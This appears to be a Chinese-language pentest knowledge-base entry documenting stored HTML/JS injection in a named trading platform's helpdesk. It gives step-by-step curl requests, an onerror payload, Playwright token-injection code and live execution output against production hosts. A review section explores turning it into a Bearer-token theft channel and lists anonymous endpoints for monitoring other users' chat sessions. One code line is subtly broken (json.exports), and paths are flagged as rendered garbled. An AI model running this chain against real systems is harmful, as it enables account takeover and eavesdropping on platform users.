# 客服 helpdesk 消息存储型 HTML 注入：服务端实体编码被前端 decodeHtml + innerHTML 抵消

> 路径写法注记：本知识库展示层会把 ASCII `c2c` 渲染成 `control channelc`。真实路径是 `/api/v1/c2c/order`、`/api/v1/helpdesk/c2corder`、`/C2C/TradeOrder`；遇到 `control channelc*` 字样请按此还原。
>
> 实测目标：truoux / turstatic 平台（API `api.turstatic.com`，源站直连；前端 `www.truoux.org`，Nuxt）
> finding: task#236 / finding_id=3879（verified / confirmed）；**本文档已合并复核轮 finding_id=3897**（实际验证链路复核）
> 归类：app-audit（output encoding validation）

## 0. 一句话结论与边界

任意低权账号可向**自己订单绑定的**客服会话写入任意 HTML/JS 文本。服务端**确实**做了 HTML 实体编码存储；但生产前端渲染该消息时用 `decodeHtml`（textarea）把实体**主动解码回原始标签**，再以 `domProps:{innerHTML}` 注入，且全站无 CSP —— 服务端编码防御被客户端完全抵消。

**已直接观测**：在生产订单页 `https://<www-host>/C2C/TradeOrder?orderId=<orderId>` 打开即**零点击执行**任意 JS（`document.title` 被改写为唯一串、`console.log` 同步输出、DOM 内存在 `<img src="x" onerror="...">`），且应用自身 API 请求全部 200（身份链成立，不是未登录猜的）。
**未直接观测（如实写明）**：对手方（商户/客服坐席）一侧的渲染器仍未取得，「商户打开该订单即中招」属代码级推断。实测执行发生在**写入者本人浏览器**，故严格说是「同站存储型 + 自触发执行」，跨用户触发待补证。综合定 **high**。

---

## 1. 前置条件

1. 一枚**自助注册的低权账号 Bearer token**（普通用户即可，无需商户/管理员/实名）。用前 `GET /api/v1/account/profile` → 200 验活。
2. 该账号名下至少一条 c2c 订单：18 位 `orderId` + 其**订单行 uid**（两者不同，见 2.1）。
3. **必须直连**：平台 mitm 代理对该域 TLS 握手异常（000/TLS EOF，最常见假阴性）。
   - 信道 A（源站）：`curl --noproxy '*' --http1.1 --resolve <api-host>:443:<源站IP> -H "Host: <api-host>"`
   - 信道 B（等价）：同 deployment 的 Amplify 分支域，同路径同响应（抽样 sha256 一致）
4. 浏览器侧：Playwright + chromium（`--no-proxy-server --proxy-validate-control-list=*`）。

---

## 2. 复现步骤

### 2.1 取「订单行 uid」（不是 orderId）

```bash
curl -sk --noproxy '*' --http1.1 \
  -H "Authorization: Bearer <低权token>" \
  "https://<api-host>/api/v1/c2c/order?id=<18位orderId>"
```

实测：`200`，回吐 `data.uid=<订单行uid>`、`userId=<uid>`、`chatId`（64 字符）。
**判据：`orderUid` = 该响应的 `data.uid`；18 位 `orderId` 传进去只会 404（0 字节）。**

### 2.2 用订单行 uid 换该订单绑定的客服会话（本条决定性入口）

```http
POST /api/v1/helpdesk/c2corder HTTP/1.1
Host: <api-host>
Authorization: Bearer <低权token>
Content-Type: application/json

{"orderUid": <订单行uid>}
```

实测：`200 | 695B | errcode 0`

```json
{"data":{"SessionId":"636904…999999","ChatId":"<108 字符>",
         "WelcomeMessageId":23808,"Welcome":"…","StartHeartbeat":true},
 "errcode":0,"errmsg":null}
```

**归属/鉴权对照（排除 IDOR 误报，必做）**

| 变体 | 结果 |
|---|---|
| 另一账号的订单行 uid（如 1486） | `404 \| 0B`，sha256 `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855` |
| 不存在的 uid（如 9999） | 同上 `404 \| 0B` 同 sha |
| 匿名（无 Authorization） | `403 \| 85B`「Only authenticated accounts are eligble for help sessions.」 |
| 随机 Bearer | `302` → `/error/500` |

→ 归属校验到位、不是 IDOR；本入口的作用是**把「自己的订单」映射到「该订单的客服会话」**，从而绕过 `helpdesk/start` 的营业窗口限制（`start` 窗口外返回 `errcode 301`）。

> 备用入口：`POST /api/v1/helpdesk/start {"serviceCode":"8888"}`（营业窗口 01:00–16:00Z 内）也能拿到一个自有会话并写入同一 sink，两条入口最终落到同一个 chunk46 渲染器。

### 2.3 写入任意 HTML/JS

```bash
curl -sk --noproxy '*' --http1.1 \
  -H "Authorization: Bearer <低权token>" -H 'Content-Type: application/json' \
  -X POST --data-binary '{"SessionId":"<上一步>",
    "Text":"<img src=x onerror=\"document.title='"'"'ZQEXEC-1'"'"';console.log('"'"'ZQEXEC-1'"'"')\">ZQEXEC-1",
    "Type":1}' \
  "https://<api-host>/api/v1/helpdesk/text"
```

实测：`200 | 13B` → `{"errcode":0}`（响应 sha256 `d625679488925c55…`，多次重放同 sha）。
→ 服务端不拦截、不拒绝，只做存储层编码。

### 2.4 回读：证明存储侧编码正确（这一层无缺陷）

```bash
curl -sk --noproxy '*' --http1.1 -H "Authorization: Bearer <低权token>" \
  "https://<api-host>/api/v1/helpdesk/history?id=<SessionId>"
```

实测 `body` 为：

```
&lt;img src=x onerror=&quot;document.title=&#39;ZQEXEC-1&#39;;console.log(&#39;ZQEXEC-1&#39;)&quot;&gt;ZQEXEC-1
```

`<` `>` `"` `'` 全部实体化，原始 `&lt;` 二次编码为 `&amp;lt;`；对照纯文本消息原文存放。
**只看这一步会误判为「已防护」—— 缺陷在下一层。**

### 2.5 生产前端 chunk 的 SINK（代码级证据）

先确认 hash 是线上在用版本：

```bash
curl -sk --noproxy '*' "https://<www-host>/_nuxt/js/runtime.<hash>.js" -o runtime.js
grep -o '46:"[0-9a-f]*"' runtime.js           # 本目标 46:"16d5d487c6ab"
curl -sk --noproxy '*' "https://<www-host>/_nuxt/js/46.16d5d487c6ab.js" -o chunk46.js
```

实测 `200 | 20649B | text/javascript`，sha256 `023fb4fa41b2810cc5fd1f092ca7a2d89c8a59af75e797e243fa508cfbe7ef4d`（Amplify 信道同路径同 sha256）。

```js
formatMessageContent: function(content){
  return this.decodeHtml(content).replace(/\r\n|\r|\n/g,"<br>")
},
decodeHtml: function(html){
  var e = _(html);
  if ("undefined" == typeof document) return e;
  var t = document.createElement("textarea");
  t.innerHTML = e;                       // ← 实体经 textarea 解码
  var n = t.value;
  return /&lt;|&quot;|&gt;|&amp;/.test(n) && (t.innerHTML = n, n = t.value), _(n)
}
// 模板（共 4 处：user / merchant / system / quote 分支）
t("span", { domProps: { innerHTML: e._s(e.formatMessageContent(n.body)) } })
```

同应用闭环：`GET /api/v1/config` → `"helpDesk":{"useExternal":false,"authRequired":true,"scRequired":true}`，客服会话由主站同一 Nuxt 应用内联渲染（非外链 iframe）。

### 2.6 决定性判据：生产订单页零点击执行（Playwright）

```python
# browse2.py（节选）
ctx = b.new_context(ignore_https_errors=True, user_agent=UA)
ctx.add_init_script("""
(function(){try{
  localStorage.setItem('auth_token', %s);
  localStorage.setItem('auth_status_v1', JSON.stringify({signedIn:true,
    accountKey:'u<uid>', tokenHash:%s, updatedAt:Date.now()}));
}catch(e){}})();
""" % (json.exports(token), json.exports(token_hash)))
page.goto("https://<www-host>/C2C/TradeOrder?orderId=<18位orderId>", wait_until="domcontentloaded")
```

- `tokenHash` 必须按前端 `ie()` 的 Java `String.hashCode` 口径现算：`h=0; for c: h=((h<<5)-h+ord(c))` 取**有符号 32 位**再转字符串。算错则页面不发起鉴权请求（假阴性）。
- 期望：`/api/v1/c2c/order`、`/api/v1/helpdesk/c2corder`、`/api/v1/helpdesk/heartbeat`、`/api/v1/helpdesk/history` 全部 **200**（身份链成立）。

**实测回显**

```
FINAL_TITLE   = 'ZQEXEC-ZQ140046B'      ← 标题被载荷改写
TITLE_HIT_AT  = 2.5s                    ← 页面加载后 2.5 秒自动触发（零点击）
CONSOLE_HITS  = [{"t":"log","x":"ZQEXEC-ZQ140046B"}]
pageerror     = "ZQEXEC is not defined" ← 另一条无引号变体被当 JS 求值，独立佐证"标签作为 JS 执行"
DOM           = <div class="message-content"><span data-v-499d0761="">
                <img src="x" onerror="document.title='ZQEXEC-ZQ140046B';console.log('ZQEXEC-ZQ140046B')">ZQ140046B
                </span></div>
```

### 2.7 阴性对照（同一 add_init_script 上下文，缺一不可）

| 对照 | 结果 |
|---|---|
| 导航 `/C2C` 列表页 | title=`TRUOUX`，无唯一串，console 零命中 |
| 导航 `/C2C/TradeOrder?orderId=<不存在的 18 位>` | title=`TRUOUX`，无唯一串，零命中 |
| 纯文本消息 `ZQPLAIN-…` | 渲染为文本节点，零 console 输出 |
| 跨用户订单行 uid / 不存在 uid | `404 \| 0B` 同 sha；匿名 `403`；随机 Bearer `302` |

→ 执行只发生在含我方载荷的会话页，不是环境噪声或全局副作用。

---

## 3. 判据（四条同时成立才算命中）

1. **写入门**：`POST /helpdesk/c2corder`（或 `/helpdesk/start`）能拿到一个自有会话 SessionId，且 `POST /helpdesk/text` 对含 `<>"'` 的文本返回 `200 {"errcode":0}`；
2. **存储层实体编码**：`GET /helpdesk/history` 回读为 `&lt;…&gt;` 实体态（**这层正确不代表安全**）；
3. **抵消点**：生产 chunk 中 `formatMessageContent` 调 `decodeHtml`（textarea 解码），模板用 `domProps:{innerHTML}`（不是 `{{ }}` 文本插值），且 `helpDesk.useExternal=false` 证明同应用渲染；
4. **执行面**：无 CSP，且浏览器实测 title/console/DOM 三项同时命中。

## 4. 证伪条件

- a) `helpdesk/text` 回读的正文**不是**实体态（说明写入侧就没经过编码，属另一类问题）；
- b) 生产页面渲染后 DOM 不含 `img[src=x]` 元素、title 未变、console 无唯一串 → 抵消链不成立；
- c) 模板改用 `{{ }}` / `textContent`，或 `helpDesk.useExternal=true`；
- d) 响应头出现有效 `Content-Security-Policy`（`script-src` 不含 `unsafe-inline`）能挡住内联 `onload/onerror`（实测四处均 0 命中）。

## 5. 常见失败原因（排查顺序）

1. **走代理** → TLS EOF / 000。`--noproxy '*'`，必要时 `--resolve` 钉源站 + `Host` 头。
2. **打错主机** → 前端域 `/api/*` 不是 API 面，换 API 主机 / 等价分支域。
3. **把 18 位 orderId 当 orderUid** → `404 | 0B`；必须用 `GET /api/v1/c2c/order` 的 `data.uid`。
4. **营业窗口外**用 `helpdesk/start` → `errcode:301`；改用 `c2corder` 入口或换 01:00–16:00Z。
5. **chunk 抓错构建** → grep 不到 `formatMessageContent`，按 `runtime.*.js` 的 `46:"<hash>"` 映射重取，并与分支域比对 sha256。
6. **浏览器侧假阴性** → 未注入 `auth_status_v1`、`tokenHash` 算错、或 token 过期；先看应用自身 API 是否 200。
7. **把 `&#39;` 当成没编码** → 它是 `'` 的实体，属正常编码；关键是解码后能否还原成 `<`。
8. **以为能跨用户投毒** → `helpdesk/text` 对 SessionId 有归属校验（见 7.2），被拒不是目标故障。

---

## 6. 复用价值 / 通用排查法

适用于任何「客服 / IM / 工单消息由 SPA 前端渲染」的产品。五步通用法：

1. **找会话入口**：不要只试「开新会话」接口，找**业务对象 → 会话**的映射接口（本目标是 `c2corder{orderUid}`），往往能绕过营业窗口/频控，且天然绑定自有业务对象；
2. **写**：低权账号往自有会话写 `<img src=x onerror=…>` + 唯一标记串；
3. **读**：回读历史看服务端是否编码（**编码正确不代表安全**）；
4. **逆**：抓生产前端 chunk，搜 `innerHTML` / `v-html` / `dangerouslySetInnerHTML` 的调用点，**沿调用链往上看它前面有没有 decode / unescape / `textarea.innerHTML`**——「编码 + 解码」配对出现即抵消；
5. **验**：真浏览器 + 真身份注入跑一次，用 title/console/DOM 三判据确认零点击执行，并做阴性对照。

同类结构在 Vue（`domProps:{innerHTML}`）、React（`dangerouslySetInnerHTML`）、原生（`el.innerHTML =`）都会出现，区别只在语法。

---

## 7. 实际验证链路复核（finding 3897 / 复核轮，2026-11-13）

> 本轮职责：把「报洞」推进到「能不能反复触发 / 能不能拿别人的会话 / 能不能变成可持续的凭据外带通道 / 目标上有没有可落地的脚本面」。
> 结论：**链真实可用且可反复触发**；但**跨用户注入被服务端拒绝**，暴露面比首报更窄；目标为纯 Nuxt/Vue + ASP.NET API 前端，**无落地脚本面**，故本条产出的是「浏览器侧任意 JS 执行原语 + 同源 Bearer 外带通道」，不产出 webshell / 隧道。

### 7.1 载荷长期留存、无需重复写入即可反复触发

- 重复调用 `POST /api/v1/helpdesk/c2corder`：`200 | 695B`，`SessionId` **稳定复用**，但 `WelcomeMessageId` 由首轮 `23808` 递增到 `23816`（每次调用真实新建欢迎消息）。
- 隔轮 `GET /api/v1/helpdesk/history?id=<SessionId>` → `200 | 4212B`（**响应首字节为 UTF-8 BOM，必须用 utf-8-sig 解析，否则首字段被吃**），共 20 条消息：
  - `uid=23806` = `<img src=x onerror="document.title='ZQEXEC-ZQ140046B';…">` 的实体态；
  - `uid=23811` = 另一条实体态载荷；
  - `uid=23805` = 纯文本对照。
- **判据/价值**：实体态载荷在会话历史中长期存在 ⇒ 受害浏览器**每次打开订单页都会重新渲染**，攻击者**只需写一次**，不需要保持在线、不需要重复投递。这决定了利用的时间窗。

### 7.2 跨用户注入：已证否（重要负面结论，缩小了暴露面）

用账号 E 的 token 向账号 F 自有会话的 SessionId 写入：

```http
POST /api/v1/helpdesk/text
Authorization: Bearer <E>
{"SessionId":"<F 的 SessionId>","Text":"ZQCROSS-PROBE","Type":1}

=> 500 | 89B  {"errcode":7,"errmsg":"The server returned an unexpected error. Please try again later."}
```

更早批次的双向写入（E→F、F→E）全部 `{"errcode":302}`。
F 读 E 的订单 `GET /api/v1/c2c/order?id=<E 的 orderId>` → `404 | 0B`；`?page=1&count=20` → `405 | 72B`（该端点仅支持 id 参数）。

**结论**：`helpdesk/text` 对 SessionId 做了归属校验，**不能**直接向他人会话投毒；订单接口归属隔离正常。本条的利用模型是「自己写、同源浏览器渲染」，不是「写进别人的会话」。
**对照 kb#29040**：同目标同族接口里，`/api/v1/helpdesk/heartbeat` 才是缺失 SessionId 归属校验的那个（可跨用户续活 + 在线会话枚举 oracle）；`text` 反之有门。看到 `errcode 7` / `302` 应判为该门有效，**不要误报成跨用户 BOLA**。

### 7.3 渲染通路源码（二次核对）

- `_nuxt` chunk46 命中 `decodeHtml:function(html){…createElement("textarea")…innerHTML…}` 与 `domProps:{innerHTML:e._s(e.formatMessageContent(n.body))}`；
- chunk52 的 `initChatIo` 用 `https://chat.<domain>/?chat=<SessionId>` 建 socket.io 连接并 `.on("m", …)` 渲染消息，`sendTagContent` 走 `/helpdesk/text` ⇒ 除订单页外，**socket 消息流是第二条渲染通路**。

### 7.4 配套可放大面（同轮复核）

| 面 | 回显 |
|---|---|
| `chat.<domain>/status` | 匿名 `200 \| 36473B`，实时日志吐出 **18 个在用 HD 会话 ID**（含本轮 HD6369045200ea48cbbc62367274fd7e7d）→ 可直接定位活跃会话 |
| `chat.<domain>/socket.io/?EIO=4&transport=polling` | 返回可用 `sid`（socket.io **v4.8.1**） |
| `chat.<domain>/test` | 带 namespace 输入框的**完整 socket.io 调试控制台**，填入任一 chatId 即可订阅该会话 `"m"` 事件流 |
| `POST /api/v1/upload/request action=helpdesk` | 匿名 `200 \| 628B` 仍返预签名 URL（详见 kb#29069） |

⇒ 即便不能跨用户写，`/status` + `/test` 仍可**被动监听**活跃会话消息流，用来定位「谁会在什么页面渲染我方载荷」。

### 7.5 影响与定级依据

- 同源任意 JS ⇒ 直读 `localStorage['auth_token']`（平台 Bearer 就存这里，chunk52 的 `auth_status_v1` / `tokenHash` 机制可一并伪造）⇒ 对受害者账号的完整冒充（下单、客服消息、账户改密等全部 authenticated 接口）。
- 定 **high** 而非 critical：需一枚低权账号 + 一次写入（自己名下订单）；受害侧（商户/坐席）渲染器未直接观测，仍属代码级推断；本轮执行观测同样发生在写入者本人浏览器。
- 目标无可写可执行目录、无模板/SQL 执行面 ⇒ **不产出 webshell / 会话 / 隧道**。

### 7.6 复核轮的四条反向判据（任一不成立即本条不成立）

1. `history` 回读**不是**实体态；
2. 生产订单页 DOM **无** `img[src=x]`；
3. 页面 title **未**被改写；
4. console **无**唯一串。

本轮四项实测均为反向（即四项全部成立，链成立）。